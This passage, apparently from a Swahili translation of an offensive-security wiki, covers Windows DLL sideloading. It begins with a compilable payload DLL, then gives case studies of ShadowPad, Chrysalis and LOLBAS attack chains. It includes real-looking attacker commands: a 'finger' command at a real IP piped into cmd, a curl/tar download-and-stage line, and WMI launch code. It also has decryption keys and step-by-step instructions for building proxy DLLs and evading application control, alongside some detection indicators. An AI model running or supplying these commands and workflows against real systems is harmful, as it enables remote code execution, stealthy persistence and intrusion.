// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Kwa mahitaji ya exports, tumia mfumo wa proxying (kwa mfano, DLLirant/Spartacus) kutengeneza DLL inayopitisha miito ambayo pia hutekeleza payload yako.

- Mbinu hii hutegemea jinsi host binary inavyotafuta majina ya DLL. Ikiwa host hutumia njia kamili au chaguo salama za upakiaji (kwa mfano, LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), hijack inaweza kushindwa.
- KnownDLLs, SxS, na forwarded exports zinaweza kuathiri mpangilio wa kipaumbele na lazima zizingatiwe wakati wa kuchagua host binary na seti ya exports.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Triad zenye saini + payload zilizosimbwa kwa njia fiche (uchunguzi kifani wa ShadowPad)

Check Point ilieleza jinsi Ink Dragon inavyosambaza ShadowPad kwa kutumia **triad ya faili tatu** ili ifanane na programu halali huku payload kuu ikibaki imesimbwa kwa njia fiche kwenye diski:<sup>[[12]](#references)</sup>

1. **Host EXE yenye saini** – programu za wachuuzi kama AMD, Realtek, au NVIDIA hutumiwa vibaya (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Washambuliaji huipa executable jina jipya ili ionekane kama Windows binary (kwa mfano `conhost.exe`), lakini saini ya Authenticode hubaki halali.
2. **Loader DLL hasidi** – huwekwa kando ya EXE kwa jina linalotarajiwa (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). Kwa kawaida DLL hiyo ni MFC binary iliyofichwa kwa kutumia mfumo wa ScatterBrain; kazi yake pekee ni kutafuta blob iliyosimbwa kwa njia fiche, kuisimbua, na kupakia ShadowPad kwenye kumbukumbu kwa mbinu ya reflective mapping.
3. **Blob ya payload iliyosimbwa kwa njia fiche** – mara nyingi huhifadhiwa kama `<name>.tmp` katika saraka hiyo hiyo. Baada ya kupakia payload iliyosimbuliwa kwenye kumbukumbu, loader hufuta faili ya TMP ili kuondoa ushahidi wa uchunguzi wa kidijitali.

Maelezo kuhusu mbinu zinazotumika:

* Kuipa EXE yenye saini jina jipya (huku `OriginalFileName` ya awali ikibaki kwenye kichwa cha PE) huiwezesha kujifanya Windows binary na bado kubaki na saini ya mchuuzi; kwa hiyo, iga desturi ya Ink Dragon ya kuweka binary zinazoonekana kama `conhost.exe` lakini kwa kweli ni zana za AMD/NVIDIA.
* Kwa sababu executable inaendelea kuaminika, kwa mifumo mingi ya udhibiti wa programu zinazoruhusiwa, unachohitaji ni kuweka DLL yako hasidi kando yake. Zingatia kubinafsisha loader DLL; kwa kawaida programu mama yenye saini inaweza kuendeshwa bila kubadilishwa.
* Decryptor ya ShadowPad inatarajia blob ya TMP iwe kando ya loader na iruhusu kuandikwa ili iweze kujaza faili hiyo sufuri baada ya kuipakia kwenye kumbukumbu. Hakikisha saraka inaruhusu kuandikwa hadi payload ipakie; ikishakuwa kwenye kumbukumbu, faili ya TMP inaweza kufutwa bila kuathiri OPSEC.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS stager + mnyororo wa kupakia archive kwa hatua kupitia sideloading (finger → tar/curl → WMI)

Waendeshaji huchanganya DLL sideloading na LOLBAS ili DLL hasidi iliyo kando ya EXE inayoaminika iwe artefakti pekee ya kipekee kwenye diski:<sup>[[1]](#references)</sup>

- **Loader ya amri za mbali (Finger):** PowerShell iliyofichwa huanzisha `cmd.exe /c`, huchukua amri kutoka kwa seva ya Finger, na kuzipitisha kwa `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` hupokea maandishi kupitia TCP/79; `| cmd` hutekeleza jibu la seva, hivyo kuwawezesha waendeshaji kubadilisha hatua ya pili upande wa seva.

- **Upakuaji na ufunguaji wa kumbukumbu iliyobanwa kwa zana zilizojengewa ndani:** Pakua kumbukumbu iliyobanwa yenye kiendelezi kinachoonekana kuwa salama, ifungue, kisha andaa programu lengwa ya sideload pamoja na DLL ndani ya folda yenye jina nasibu chini ya `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` huficha maendeleo na hufuata uelekezaji upya; `tar -xf` hutumia tar iliyojengwa ndani ya Windows.

- **Uzinduzi wa WMI/CIM:** Anzisha EXE kupitia WMI ili telemetry ionyeshe mchakato ulioundwa na CIM huku ikipakia DLL iliyowekwa katika eneo moja nayo:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Hufanya kazi na faili za binary zinazopendelea DLL za ndani (k.m., `intelbq.exe`, `nearby_share.exe`); payload (k.m., Remcos) huendeshwa chini ya jina linaloaminika.

- **Uwindaji:** Toa tahadhari `forfiles` inapotumia `/p`, `/m`, na `/c` kwa pamoja; hali hii si ya kawaida nje ya skripti za usimamizi.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Uchunguzi wa Kisa: NSIS dropper + sideload ya Bitdefender Submission Wizard (Chrysalis)

Uvamizi wa hivi karibuni wa Lotus Blossom ulitumia vibaya mnyororo wa masasisho unaoaminika kuwasilisha dropper iliyofungashwa kwa NSIS, ambayo iliandaa sideload ya DLL pamoja na payload zilizohifadhiwa kikamilifu kwenye kumbukumbu.<sup>[[13]](#references)</sup>

Mtiririko wa mbinu
- `update.exe` (NSIS) huunda `%AppData%\Bluetooth`, huiweka alama ya **HIDDEN**, huweka `BluetoothService.exe` ya Bitdefender Submission Wizard iliyobadilishwa jina, `log.dll` hasidi, na blob iliyosimbwa `BluetoothService`, kisha huanzisha EXE hiyo.
- EXE mwenyeji huingiza `log.dll` na kuita `LogInit`/`LogWrite`. `LogInit` hupakia blob kwa mmap; `LogWrite` huisimbua kwa mtiririko maalumu unaotegemea LCG (vithibiti **0x19660D** / **0x3C6EF35F**, nyenzo za ufunguo zinazotokana na hash ya awali), huandika shellcode iliyosimbuliwa juu ya buffer, huachilia kumbukumbu za muda, na kuhamishia utekelezaji kwenye shellcode hiyo.
- Ili kuepuka IAT, loader hutambua API kwa kufanya hashing ya majina ya export kwa kutumia **FNV-1a basis 0x811C9DC5 + prime 0x1000193**, kisha hutumia uchanganyaji wa mwisho wa mtindo wa Murmur (**0x85EBCA6B**) na kulinganisha matokeo na hash lengwa zilizoongezwa salt.

Shellcode kuu (Chrysalis)
- Husimbua moduli kuu inayofanana na PE kwa kurudia add/XOR/sub kwa ufunguo `gQ2JR&9;` katika mipito mitano, kisha hupakia `Kernel32.dll` → `GetProcAddress` kwa njia inayobadilika ili kukamilisha utambuzi wa import.
- Hujenga upya mifuatano ya majina ya DLL wakati wa utekelezaji kupitia mabadiliko ya bit-rotate/XOR kwa kila herufi, kisha hupakia `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Hutumia resolver ya pili inayopitia **PEB → InMemoryOrderModuleList**, kuchanganua kila jedwali la export katika vipande vya baiti 4 kwa uchanganyaji wa mtindo wa Murmur, na kurejea kwa `GetProcAddress` tu ikiwa hash haijapatikana.

Mipangilio iliyopachikwa na C2
- Mipangilio iko ndani ya faili `BluetoothService` iliyowekwa kwenye **offset 0x30808** (ukubwa **0x980**) na husimbuliwa kwa RC4 kwa ufunguo `qwhvb^435h&*7`, na kufichua URL ya C2 na User-Agent.
- Mawasiliano ya beacon huunda wasifu wa host uliotenganishwa kwa nukta, huongeza tagi `4Q` mwanzoni, kisha huusimba kwa RC4 kwa ufunguo `vAuig34%^325hGV` kabla ya kutumia `HttpSendRequestA` kupitia HTTPS. Majibu husimbuliwa kwa RC4 na kuelekezwa kulingana na tagi (`4T` shell, `4V` utekelezaji wa process, `4W/4X` uandishi wa faili, `4Y` usomaji/utoaji wa data, `4\\` uondoaji, `4` uorodheshaji wa drive/faili pamoja na hali za uhamishaji kwa vipande).
- Hali ya utekelezaji hutegemea hoja za CLI: bila hoja = kusakinisha njia ya kudumisha uwepo (service/Run key) inayoelekeza kwa `-i`; `-i` huanzisha tena programu yenyewe kwa `-k`; `-k` huruka usakinishaji na kuendesha payload.

Loader mbadala iliyoonekana
- Uvamizi huohuo uliweka Tiny C Compiler na kutekeleza `svchost.exe -nostdlib -run conf.c` kutoka `C:\ProgramData\USOShared\`, huku `libtcc.dll` ikiwa kando yake. Msimbo chanzo wa C uliotolewa na mshambuliaji ulikuwa na shellcode iliyopachikwa; ulikusanywa na kuendeshwa kwenye kumbukumbu bila kuandika PE kwenye diski. Rudia kwa kutumia:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Hatua hii ya kukusanya na kuendesha inayotegemea TCC iliingiza `Wininet.dll` wakati wa utekelezaji na kupakua shellcode ya hatua ya pili kutoka URL iliyowekwa moja kwa moja kwenye msimbo, na hivyo kutoa loader inayonyumbulika inayojifanya kuwa utekelezaji wa compiler.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sideloading kwa kutumia host iliyosainiwa, proxy ya exports na kusimamisha thread ya host

Baadhi ya minyororo ya DLL sideloading huongeza **mbinu za kuimarisha uthabiti** ili host halali iendelee kufanya kazi kwa muda wa kutosha kupakia hatua za baadaye bila matatizo, badala ya kuacha kufanya kazi baada ya DLL hasidi kupakiwa.<sup>[[11]](#references)</sup>

Muundo ulioonekana
- Weka EXE inayoaminika pamoja na DLL hasidi inayotumia jina la dependency linalotarajiwa, kama `version.dll`.
- DLL hasidi **hupitisha kila export inayotarajiwa kupitia proxy** hadi kwenye DLL halisi ya mfumo (kwa mfano `%SystemRoot%\\System32\\version.dll`) ili utatuzi wa imports uendelee kufanikiwa na mchakato wa host uendelee kufanya kazi.
- Baada ya kupakiwa, DLL hasidi **hubadilisha entry point ya host kwa patch** ili thread kuu iingie kwenye kitanzi kisichoisha cha `Sleep` badala ya kutoka au kuendesha njia za msimbo ambazo zingekatisha mchakato.
- Thread mpya hufanya kazi halisi hasidi: hufumbua kwa usimbuaji jina au path ya DLL ya hatua inayofuata (RC4/XOR hutumika mara nyingi), kisha huianzisha kwa `LoadLibrary`.

Kwa nini hili ni muhimu
- DLL proxying ya kawaida huhifadhi uoanifu wa API, lakini haihakikishi kwamba host itaendelea kufanya kazi kwa muda wa kutosha kwa hatua za baadaye.
- Kuweka thread kuu kwenye `Sleep(INFINITE)` ni njia rahisi ya kuufanya mchakato uliosainiwa ubaki kwenye kumbukumbu huku loader ikifanya ufumbuaji wa usimbuaji, maandalizi ya hatua inayofuata, au uanzishaji wa muunganisho wa mtandao kwenye worker thread.
- Kutafuta `DllMain` inayotia shaka pekee kunaweza kukosa muundo huu ikiwa tabia ya kuvutia hutokea baada ya entry point ya host kubadilishwa kwa patch na thread ya pili kuanza.

Mtiririko wa kazi wa msingi
1. Nakili EXE ya host iliyosainiwa na utambue DLL ambayo huitafuta kutoka kwenye saraka ya ndani.
2. Tengeneza DLL ya proxy inayotoa functions zilezile na kuzielekeza kwenye DLL halali.
3. Ndani ya `DllMain(DLL_PROCESS_ATTACH)`, unda worker thread.
4. Kutoka kwenye thread hiyo, badilisha entry point ya host au routine ya kuanzisha thread kuu kwa patch ili irudie `Sleep` kwenye kitanzi.
5. Fumbua kwa usimbuaji jina/config ya DLL ya hatua inayofuata na uite `LoadLibrary` au upakie payload kwa manual mapping.

Viashiria vya kufuatilia kwa ulinzi
- Michakato iliyosainiwa inayopakia `version.dll` au maktaba nyingine zinazotumika sana kutoka kwenye saraka yake ya programu badala ya `System32`.
- Patch za kumbukumbu kwenye entry point ya mchakato muda mfupi baada ya image kupakiwa, hasa jumps/calls zilizoelekezwa upya kwenye `Sleep`/`SleepEx`.
- Threads zilizoundwa na DLL ya proxy ambazo mara moja huita `LoadLibrary` kwenye DLL ya pili yenye jina lililofumbuliwa kwa usimbuaji.
- DLL za proxy zinazotoa exports zote, zilizowekwa kando ya executable za wauzaji ndani ya saraka za muda za maandalizi zinazoweza kuandikwa, kama `ProgramData`, `%TEMP%`, au paths za archive zilizofunguliwa.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Red Canary – Maarifa ya Kijasusi: Januari 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Upandishaji wa Haki kwa Kutumia TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: Utekaji wa DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Utekaji wa DLL katika Windows. Mfano rahisi wa C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore Yasambaza Malware Mpya Inayolenga Ulaya](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: Utekaji wa DLL Unapokutana na Visaidizi vya Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Waigaji wa Kidijitali: Muundo wa Kampeni za Uigaji Zinazobadilika na Kusambaza Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Maslahi Yanayokutana: Uchambuzi wa Vikundi vya Vitisho Vinavyolenga Serikali ya Asia ya Kusini-Mashariki](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Ndani ya Ink Dragon: Kufichua Mtandao wa Relay na Utendaji wa Ndani wa Operesheni ya Mashambulizi ya Siri](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Backdoor ya Chrysalis: Uchambuzi wa Kina wa Zana za Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → Mnyororo wa utekaji wa DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Kufuatilia Kampeni za Ujasusi za 2026 za Screening Serpens, APT ya Iran](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – Kipengele cha `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – Kipengele cha `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – Kipengele cha `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – Kipengele cha `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – Kipengele cha `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – Kipengele cha `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Haraka na Hasira: Operesheni za Nimbus Manticore Wakati wa Mgogoro wa Iran](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Vitendo vya Task](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 Yalenga Serikali za Asia ya Kusini-Mashariki na Miundombinu Muhimu](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Kuunda Upya na Kugundua Utekaji wa Mpangilio wa Utafutaji wa DLL wa Windows kwa Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Kutengeneza maktaba za native kwa kutumia Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Native exports kwa kutumia Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Mpangilio wa utafutaji wa dynamic-link library](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Muundo wa PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Kufichua Lahaja ya SectopRAT Iliyopachikwa Katika Programu Halali](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Kuiba LIGHTSHOW (Sehemu ya Kwanza)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operesheni FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Mfumo wa NetamLoader wa kupakia .NET unaotegemea XAML](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks Yateka Utaratibu wa Kutangaza Chapa ya Sogou Input Method](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
